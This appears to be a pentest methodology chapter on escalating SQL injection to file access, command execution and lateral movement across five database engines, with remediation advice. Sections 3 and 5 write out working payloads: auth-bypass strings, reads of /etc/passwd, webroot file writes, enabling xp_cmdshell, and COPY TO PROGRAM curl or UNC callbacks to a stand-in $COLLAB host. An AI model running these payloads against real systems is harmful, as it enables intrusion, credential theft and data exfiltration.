# Chain 03 — SQL Injection → File Read/Write → RCE and Host Compromise

> **Chain class:** Injection → database access → OS/file/credential stepping stones → code execution · **Typical severity:** High (data) → Critical (RCE/credential reuse) · **Related:** [vulns/01-sql-injection.md](../vulns/01-sql-injection.md) · [payloads/sqli.md](../payloads/sqli.md) · [chains/04-lfi-to-rce.md](04-lfi-to-rce.md) · [chains/08-auth-bypass-to-admin.md](08-auth-bypass-to-admin.md)

---

## TL;DR

SQL injection starts as an interpreter boundary bug; escalation depends on the **database engine, privileges, filesystem/network access, and application context**. Real-world escalation paths:

```text
SQLi (confirmed with bool/time/error/UNION proof)
  ├─ Auth bypass (login as admin) → admin panel → file upload/template/RCE/feature abuse
  ├─ Read DB → credentials, secrets, API keys, session tokens → reuse to other services (DB, SSH, cloud, admin)
  ├─ Read files (LOAD_FILE/COPY/pg_read_file/xp_dirtree) → source, config, .env, SSH keys, cloud metadata (via SSRF)
  ├─ Write files (INTO OUTFILE/COPY TO/write via SQLite/Postgres) → web root script → RCE (if privileged/file perms allow)
  ├─ Database OS execution features:
  │    MSSQL: xp_cmdshell, OLE Automation, CLR, agent jobs, linked servers
  │    PostgreSQL: COPY ... PROGRAM (superuser), large objects/lo_import/lo_export, plpython/perl/u, extensions
  │    MySQL: UDF (plugin dir write; FILE priv), general_log/outfile to webroot, cron via file write
  │    Oracle: Java stored procedures, DBMS_SCHEDULER, UTL_FILE/UTL_HTTP, external tables
  │    SQLite: load_extension (if enabled), ATTACH DATABASE write, RCE via web/app features
  └─ SSRF/lateral movement via DB network features (MSSQL linked servers, Oracle UTL_HTTP, Postgres dblink/COPY PROGRAM)
```

The environment (DB user privileges, `secure_file_priv`, `xp_cmdshell` state, OS user, webroot path, outbound network, WAF) decides which branch exists. **Prove the minimum**: data read/auth bypass for impact, file read for a harmless file, or OS identity command for RCE — do not run destructive features, persistence, or bulk data extraction. Use labs and explicit scope for RCE/file-write techniques.

> **Safety:** SQLi exploitation can damage data, lock tables, or execute commands. Stick to read-only proofs (boolean/time/UNION of constants/version) unless the engagement explicitly authorizes file read/RCE and the program permits it. Avoid `DROP`, `UPDATE`, `DELETE`, `INSERT` side effects, heavy `SLEEP`s, stacked queries with side effects, and writing webshells on shared/production systems without explicit permission and cleanup plan. This repo avoids raw PHP webshell one-liners; use generation/bypass guidance only in labs.

---

## 1. Preconditions by target branch

| Branch | Needs | Notes |
|---|---|---|
| Auth bypass → admin | Injectable login/query, weak auth logic | Often fastest route to admin features (uploads, templates, data). See [chains/08-auth-bypass-to-admin.md](08-auth-bypass-to-admin.md) |
| Read DB → creds/secrets | UNION/boolean/error or blind extraction | Extract minimal rows (e.g., one admin hash, API keys table, users schema). Crack hashes offline only for your test/lab or authorized scope |
| File read | DB privilege/feature: MySQL `LOAD_FILE` + `FILE` priv + `secure_file_priv` allows path; PostgreSQL `pg_read_file`/`pg_read_binary_file` (superuser or `pg_execute_server_program` role restrictions); MSSQL `OPENROWSET(BULK...)`/`xp_dirtree`/`xp_fileexist`; Oracle `UTL_FILE`; SQLite `readfile()` extension (CLI/extension) | Paths relative to DB host, not web server (may differ) |
| File write | MySQL `INTO OUTFILE`/`DUMPFILE` + `FILE` priv + `secure_file_priv` + webroot writable by mysqld user; PostgreSQL `COPY TO '/path'` (superuser or `pg_write_server_files` role, path restrictions in managed services) or large objects `lo_export`; MSSQL `xp_cmdshell`/OLE Automation/BCP; SQLite `ATTACH DATABASE`/`VACUUM INTO` writes files; Oracle `UTL_FILE` | Often blocked on managed DB (RDS/Azure SQL/Cloud SQL) or by AppArmor/SELinux; test in labs |
| OS command execution | MSSQL `xp_cmdshell` (sysadmin, often disabled; can enable with `sp_configure` if sysadmin and policy allows — intrusive, only authorized), OLE Automation `sp_OACreate` (sysadmin), CLR assembly; PostgreSQL `COPY ... TO PROGRAM`/`PROGRAM` (superuser or `pg_execute_server_program` role; not on managed services usually), `plpython3u`/`plperlu` untrusted languages if installed, `dblink`/`postgres_fdw` for lateral; MySQL UDF (plugin dir write + FILE privilege + creation of the function; rare), `SELECT ... INTO OUTFILE` to cron/authorized_keys/webshell; Oracle Java/DBMS_SCHEDULER; SQLite load_extension | Highly environment-dependent; managed DBs usually block OS execution |
| Credential reuse / lateral | DB creds used elsewhere (SSH, cloud, admin panels, other DBs), app secrets in DB, password hashes | Read-only extraction of minimal records; test reuse only in scope |
| SSRF/network pivot | DB network functions: MSSQL `xp_dirtree`/`xp_fileexist` UNC (SMB auth), linked servers `OPENQUERY`; Oracle `UTL_HTTP`/`UTL_INADDR`; PostgreSQL `dblink`/`postgres_fdw`/`COPY PROGRAM` with curl; MySQL no direct HTTP (DNS exfil via `LOAD_FILE('\\\\host\\x')` on Windows) | Reached hosts must be in scope; don't interact with out-of-scope internal systems |

---

## 2. Chain map

```text
[1] Injection confirmed (boolean/time/error/UNION/OOB)
        │
        ├──► [A] Auth bypass / admin access ──► admin feature → upload/template/data/RCE
        │
        ├──► [B] Data extraction (minimal)
        │        ├─ users/password hashes → offline crack (authorized) → reuse
        │        ├─ API keys/cloud tokens in DB → validator read-only
        │        └─ source/config/secrets tables → more access
        │
        ├──► [C] File read (DB host)
        │        ├─ /etc/passwd (harmless first) → app config/source/.env
        │        ├─ SSH keys → host access (explicit scope)
        │        └─ cloud metadata via DB HTTP/OOB features → [01 SSRF→cloud]
        │
        ├──► [D] File write
        │        ├─ Webroot script → RCE (if webroot writable by DB)
        │        ├─ cron/authorized_keys → OS execution (authorized only; cleanup)
        │        └─ config/plugin overwrite → app RCE
        │
        └──► [E] DB OS execution (engine features)
                 ├─ MSSQL xp_cmdshell/OLE/CLR/Agent
                 ├─ PostgreSQL COPY PROGRAM/untrusted PL
                 ├─ Oracle Java/DBMS_SCHEDULER
                 ├─ MySQL UDF (rare)
                 └─ SQLite load_extension (rare)
```

---

## 3. Step-by-step by engine

### 3.1 Common first escalation: auth bypass → admin

- Classic login payloads: `' OR '1'='1'-- -`, `admin'-- -`, `' OR 1=1-- -` (adapt comment syntax per DB: `-- `, `#`, `/* */`).
- If login bypass works, **you are admin** in the app; check whether admin features lead to file upload, template editing, plugin installation, DB backup/restore, export, or user management. This path rarely needs DB OS features and is often the intended lab chain.
- Auth bypass in APIs/JWT flows: SQLi in user lookup can return first user (often admin). Don't assume; verify response/session.
- See [chains/08-auth-bypass-to-admin.md](08-auth-bypass-to-admin.md) for admin panel → RCE patterns.

### 3.2 Data extraction (minimal, non-destructive)

- Identify DBMS/version with benign expressions: `@@version` (MySQL/MSSQL), `version()` (Postgres), `v$version` (Oracle), `sqlite_version()`; use `CAST`/`CONCAT` per dialect.
- Extract minimal data: current DB user, current database, table names, targeted rows (admin credential, API keys, password reset tokens). For report proof, one row/one secret type is enough; redact.
- **Hashes → reuse:** bcrypt/argon2 are slow to crack; MD5/SHA1/NTLM hashes may crack with wordlists. Use `hashcat`/`john` on your own/lab hashes; on engagements, only crack what's authorized and needed. Reused admin passwords may unlock SSH/admin panels/other apps (test within scope).
- **Tokens in DB:** API keys, OAuth tokens, password reset tokens, session IDs can allow direct account takeover/API access. Validate read-only; avoid using tokens beyond scope.

### 3.3 File read by engine (lab/authorized scope)

**MySQL:**

```sql
-- Requires FILE privilege and secure_file_priv allowing the path (empty or dir containing file)
SELECT LOAD_FILE('/etc/passwd');
SELECT LOAD_FILE('/var/www/html/config.php');
-- Windows UNC path for SMB/DNS OOB (Windows MySQL/MariaDB): LOAD_FILE('\\\\$COLLAB\\share\\x')
```

- `secure_file_priv` value: `SELECT @@secure_file_priv;` (NULL = disabled, empty = any path, directory = only that dir). Managed DBs often disable file read/write.
- Can't read binary/large files with LOAD_FILE easily; base64 via `TO_BASE64(LOAD_FILE(...))` if size/bytes allow; errors may reveal paths.

**PostgreSQL:**

```sql
SELECT pg_read_file('/etc/passwd');                 -- superuser or pg_read_server_files
SELECT pg_read_file('/var/www/html/config.php', 0, 5000);
SELECT pg_ls_dir('/var/www');                        -- list directory
SELECT pg_read_binary_file('/etc/passwd');           -- bytea
```

- Newer PG versions restrict `pg_read_file` to superusers/pg_read_server_files; managed services often restrict to data dir or disable. `COPY FROM '/path'` / `COPY TO '/path'` similar role restrictions.
- Server-side `lo_import('/path')` imports a file as a large object (superuser by default, or a role explicitly granted `EXECUTE`/membership in file-access roles such as `pg_read_server_files`), then `lo_get`/`lo_export`; `pg_read_file` returns text; large objects can read binary/arbitrary data and exfiltrate via `encode(lo_get(...),'base64')`.

**MSSQL:**

```sql
-- Read text file (requires ADMINISTER BULK OPERATIONS or sysadmin; errors may reveal content)
SELECT * FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS x;
-- Directory listing (xp_dirtree is undocumented extended proc; often available to public)
EXEC master..xp_dirtree 'C:\inetpub\wwwroot';
EXEC master..xp_fileexist 'C:\Windows\win.ini';
-- UNC callback (SMB): EXEC master..xp_dirtree '\\$COLLAB\share';
```

- `xp_dirtree`/`xp_fileexist` can trigger SMB authentication to `$COLLAB` (NetNTLMv2 capture/relay in authorized labs) and enumerate directories; use only in scope.
- `OPENROWSET(BULK...)` errors can leak file contents or existence.

**Oracle:**

```sql
-- UTL_FILE requires directory objects/privileges and PL/SQL block; often limited
SELECT UTL_HTTP.REQUEST('http://$COLLAB/oracle') FROM dual;    -- SSRF/OOB (network ACLs may block)
SELECT DBMS_LDAP.INIT(('$COLLAB'),80) FROM dual;               -- DNS/HTTP callback
-- File read via UTL_FILE/DBMS_LOB with directory object (privileged) or Java (see 3.5)
```

**SQLite:**

- Usually no OS file read function in the web context unless an extension is loaded (`readfile` in the CLI/shell extension); `ATTACH DATABASE '/path' AS x` writes a database file, `VACUUM INTO '/path'` writes a database copy to a path writable by the SQLite process (choose a harmless path in scope or the writable webroot only when file-write impact is authorized); `load_extension` only if enabled (rare, disabled by default).

### 3.4 File write → webroot → RCE (lab/explicit scope)

Only when DB user has FILE/superuser and target path is writable by the DB process, and RCE is authorized. Check `@@secure_file_priv`, DB OS user (`SELECT @@version_compile_os`, `SELECT USER()`), and the webroot path from source, errors, or stack traces (`/etc/nginx/sites-enabled`, Apache config, `LOAD_FILE` of readable config files, framework paths).

**MySQL:**

```sql
-- Write a text file (writes as DB OS user; file must not exist for OUTFILE)
SELECT 'marker-7f3a' INTO OUTFILE '/var/www/html/marker-7f3a.txt';
-- Webroot script (use only in authorized lab; prefer non-webshell content like a harmless marker/echo)
SELECT '<?php echo "marker-7f3a"; ?>' INTO OUTFILE '/var/www/html/marker-7f3a.php';
-- DUMPFILE writes binary/single line without delimiters
SELECT 0x... INTO DUMPFILE '/var/www/html/...';
-- Lines terminated to shape file (INTO OUTFILE supports FIELDS/LINES)
SELECT 'code' INTO OUTFILE '/var/www/html/x.php' FIELDS ESCAPED BY '' LINES TERMINATED BY '';
```

- `INTO OUTFILE` fails if file exists, requires FILE, respect `secure_file_priv`; `sys_eval`/UDF path: write shared library to plugin dir (`@@plugin_dir`) via `DUMPFILE`, `CREATE FUNCTION ... SONAME`, then execute — only in labs with matching UDF library; complex and version/arch-specific.
- Writing to cron (`/etc/cron.d/...`) or `authorized_keys` requires root-owned paths/perms; rarely writable by DB user; authorized lab only, clean up.

**PostgreSQL:**

```sql
-- Superuser / pg_write_server_files:
COPY (SELECT 'marker-7f3a') TO '/var/www/html/marker-7f3a.txt';
COPY (SELECT '<?php echo "marker-7f3a"; ?>') TO '/var/www/html/marker-7f3a.php';
-- Program execution (superuser / pg_execute_server_program), lab/authorized:
COPY (SELECT '') TO PROGRAM 'id > /tmp/pg-7f3a.txt';
COPY (SELECT '') TO PROGRAM 'curl http://$COLLAB/pg-rce';
```

- `COPY TO PROGRAM` requires superuser (or role membership with `pg_execute_server_program` in PG 11+); writing files requires superuser/`pg_write_server_files` (PG 11+), and the path must be allowed by server config. Managed services (RDS etc.) usually disallow superuser/these functions.
- Large objects: `SELECT lo_from_bytea(0, decode('...','base64')); SELECT lo_export(oid,'/path');`. Server-side `lo_export` is restricted to superusers by default, or to roles explicitly granted `EXECUTE`/`pg_write_server_files`; managed services often block it.
- Untrusted languages: if `plpython3u`, `plperlu`, `plsh` etc. installed and creatable by user (`CREATE EXTENSION`/`CREATE LANGUAGE`), can execute OS commands via functions; requires superuser/owner typically.

**MSSQL:**

```sql
-- xp_cmdshell: sysadmin; check state
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;   -- intrusive changes; only authorized labs
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
-- OLE Automation (sysadmin): sp_OACreate WScript.Shell / Scripting.FileSystemObject
-- CLR assembly creation (sysadmin)
```

- Enabling `xp_cmdshell` modifies server config; do not on production unless explicitly authorized. Check if already enabled first: `SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell';` and try benign `EXEC xp_cmdshell 'whoami';` if authorized.
- `OPENROWSET`/`BULK` can read files (bulk load) but does not write them; file writes use `xp_cmdshell`/OLE/CLR/`BCP` via `xp_cmdshell`.
- Linked servers: `EXEC sp_linkedservers`, `OPENQUERY(linked, '...')` for lateral DB access.

**Oracle:**

```sql
-- PL/SQL execution requires injection into PL/SQL context or stacked queries (varies)
-- Java stored procedure / DBMS_SCHEDULER (privileged; lab only):
BEGIN DBMS_SCHEDULER.CREATE_JOB(job_name=>'x', job_type=>'EXECUTABLE', job_action=>'/bin/sh', ...); END;
-- Or Java source via CREATE OR REPLACE AND COMPILE JAVA SOURCE ...
```

- Oracle SQLi → RCE is more involved and privilege-dependent; often easier to read data/credentials or auth bypass. Managed Oracle restricts Java/scheduler/file access.

### 3.5 SQLi → SSRF/cloud metadata

- **MSSQL UNC:** `xp_dirtree '\\$COLLAB\share'` (SMB callback), `xp_dirtree '\\169.254.169.254\...'` (SMB, not HTTP, so not useful for HTTP metadata). `OPENROWSET`/`BULK` reads local/UNC paths, not HTTP(S) URLs.
- **Oracle:** `UTL_HTTP.REQUEST('http://169.254.169.254/latest/meta-data/...')` (needs network ACL & privileges; returns response up to 2000 bytes in older versions) → cloud metadata chain [01-ssrf-to-cloud.md](01-ssrf-to-cloud.md); `UTL_INADDR`/`DBMS_LDAP` for DNS/HTTP OOB.
- **PostgreSQL:** `COPY TO PROGRAM 'curl http://169.254.169.254/...'` (superuser/exec role) exfil via `$COLLAB` or write result into table/file; `dblink`/`postgres_fdw` connect to internal DBs (needs credentials/network); `plpythonu`/`plperlu` HTTP requests.
- **MySQL:** no native HTTP; DNS/SMB via UNC `LOAD_FILE('\\\\host\\share')` on Windows; UDF can run curl if installed; file write to webroot/cron alternative.
- **SQLite:** no network; rely on app features.

---

## 4. Evidence standard and safety

- **Injection proof:** raw request/response with boolean difference, time delay with median baseline, error message, or UNION output. Avoid dumping tables; show version/current_user plus one minimal target row/secret type.
- **Auth bypass proof:** login as admin using bypass payload on your own/lab instance or with permission; show session/admin page; don't modify real users.
- **File read proof:** harmless unique file (`/etc/hostname`, app marker file) or a config file with secret fields redacted; stop before reading sensitive data beyond need.
- **RCE proof (authorized):** `whoami`/`hostname`/`id` output or callback from command; do not run reverse shells/persistence unless explicitly scoped; clean up written files/created objects/functions, restore config if changed (e.g., xp_cmdshell state—only if authorized to change).
- **No data abuse:** extract only minimum rows, redact PII/passwords/tokens in report; store nothing in repo.
- **Report:** engine/version, DB user/privileges, injection type, what was validated vs potential, exact requests, files written and removed, remediation.

---

## 5. Complications and bypasses

| Obstacle | Options (authorized scope only) |
|---|---|
| WAF blocks UNION/stacked queries | Bypass library [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md); boolean/time/blind OOB; comment/whitespace/case mutations; encoding; parameter cloaking; see [vulns/01-sql-injection.md](../vulns/01-sql-injection.md) |
| `secure_file_priv` restricts MySQL file ops | `SELECT @@secure_file_priv`: if a directory is set, file operations are confined to it (an upload directory may or may not be served/executed); if the value is empty, there is no path restriction; if `NULL`, file import/export is disabled → use auth bypass/data/creds |
| DB user low privilege | Check `CURRENT_USER()`, `current_user`, `IS_SRVROLEMEMBER('sysadmin')`, `pg_has_role(current_user,'pg_execute_server_program','MEMBER')`, `SELECT * FROM session_privs` (Oracle); look for other DBs/users/creds in app data |
| Managed DB (RDS/Cloud SQL/Azure SQL) | OS/file features often disabled; focus on data, auth bypass, creds reuse, app-layer RCE via admin features, SSRF via app/DB network features if allowed |
| Webroot not writable by DB user | Find other writable/executable paths: an upload directory that serves executable files, logs for LFI poisoning, templates/plugins, cron, or `authorized_keys` if permissions allow; otherwise use DB OS execution features |
| `xp_cmdshell` disabled | Check if enabled; enabling requires sysadmin and is intrusive — only authorized labs; OLE Automation/CLR/Agent jobs alternatives (also privileged/intrusive) |
| Postgres `COPY PROGRAM` denied | Check role membership and PG version; `lo_import`/large objects, `plpython`/`plperlu` extensions, `dblink` lateral; else data/auth path |
| No outbound network from DB | Use in-band extraction (UNION/boolean/time), file read/write to webroot, or app-layer SSRF/RCE |
| Data extraction slow/blind | Use boolean/time with binary search or error-based; avoid heavy queries; OOB DNS/HTTP where available; sqlmap `--technique` tuned, low risk/threads |

---

## 6. Remediation

### Root cause (injection)

1. **Parameterized queries / prepared statements** for every SQL statement (including `ORDER BY`/identifiers via allowlist mapping, `LIKE` escaping). Avoid string concatenation/ORM raw fragments.
2. **Least-privilege DB accounts:** web app DB user should not be superuser/sysadmin, should have only needed DML on app schema (no FILE, no `xp_cmdshell`, no `pg_execute_server_program`, no `CREATE FUNCTION`, no read of other schemas/files). Managed DBs/roles to restrict file/OS features.
3. **Disable dangerous DB features** in production: `xp_cmdshell` off, OLE Automation off, CLR strict, `secure_file_priv` restrictive (MySQL), `COPY PROGRAM` superuser-only (Postgres), no `plpythonu`/untrusted languages, Oracle Java/scheduler privileges restricted; use DB firewalls/egress restrictions.
4. **Input validation/allowlists** for identifiers and limits (WAF as speed bump only).

### Defense in depth

- Keep DB and app frameworks patched; remove verbose SQL errors/stack traces from responses ([vulns/21-information-disclosure-secrets-misconfig.md](../vulns/21-information-disclosure-secrets-misconfig.md)).
- Separate DB host/network from webroot; DB cannot write to webroot; containers read-only filesystems, non-root DB user, no host mounts.
- Secrets management: don't store cloud keys/plaintext reusable passwords in app DB; hash passwords with bcrypt/argon2; rotate on leak; don't reuse DB/admin passwords across services.
- Egress filtering from DB subnet; block metadata access from DB; protect IMDSv2.
- Monitoring/alerting for SQL errors, unusual queries, `INTO OUTFILE`, `xp_cmdshell`, `COPY PROGRAM`, `LOAD_FILE`, high-volume blind queries; WAF logs.
- Regular pentests/SAST/DAST for SQLi; secure code review of raw queries/ORM fragments.

---

## 7. Checklist

- [ ] Confirmed SQLi with minimal safe proof (boolean/time/error/UNION); know DBMS/version/user/privileges
- [ ] Checked auth bypass path → admin features (may avoid DB OS features)
- [ ] Extracted only minimal data needed (one admin hash/key type); redacted; no bulk dumps
- [ ] Checked file read capability with harmless file path; respected `secure_file_priv`/roles; didn't read unnecessary secrets
- [ ] Checked file write/OS execution features only in authorized labs/scope; did not enable `xp_cmdshell`/change DB config without explicit permission
- [ ] If RCE demonstrated: used benign command (`id`/`whoami`/callback), no persistence, cleaned up written files/functions/config changes
- [ ] Tested credential reuse only within scope; hashes cracked only authorized
- [ ] Checked SSRF/lateral paths only within scope; no interaction with out-of-scope internal hosts
- [ ] Was cautious with WAF bypass; captured raw requests/evidence; avoided destructive payloads
- [ ] Report documents each chain link as validated vs potential, impact, and layering fixes (parameterization + least privilege + disable features)

---

## 8. References

- [vulns/01-sql-injection.md](../vulns/01-sql-injection.md), [payloads/sqli.md](../payloads/sqli.md)
- [chains/08-auth-bypass-to-admin.md](08-auth-bypass-to-admin.md) (auth bypass → admin → RCE), [chains/04-lfi-to-rce.md](04-lfi-to-rce.md), [chains/01-ssrf-to-cloud.md](01-ssrf-to-cloud.md)
- PortSwigger Web Security Academy SQL injection labs; **sqlmap** documentation (`--file-read`, `--file-write`, `--os-shell` only in authorized labs/explicit scope; prefer `--file-read` for proof); `--risk`/`--level` caution.
- Engine docs: MySQL `LOAD_FILE`/`INTO OUTFILE`/`secure_file_priv`/UDF; PostgreSQL `COPY`, large objects, `pg_read_file`, untrusted PLs; MSSQL `xp_cmdshell`, OLE Automation, CLR, linked servers; Oracle `UTL_HTTP`, `DBMS_SCHEDULER`, Java; SQLite extensions.
- HackTricks SQL injection → RCE pages (engine-specific, lab-focused); PayloadsAllTheThings SQL Injection; OWASP SQL Injection Prevention Cheat Sheet; CWE-89.

**Next chain:** [04 LFI → RCE](04-lfi-to-rce.md) · [00 Chain engineering](00-chain-engineering.md) · [Checklist: web app](../checklists/web-app.md)
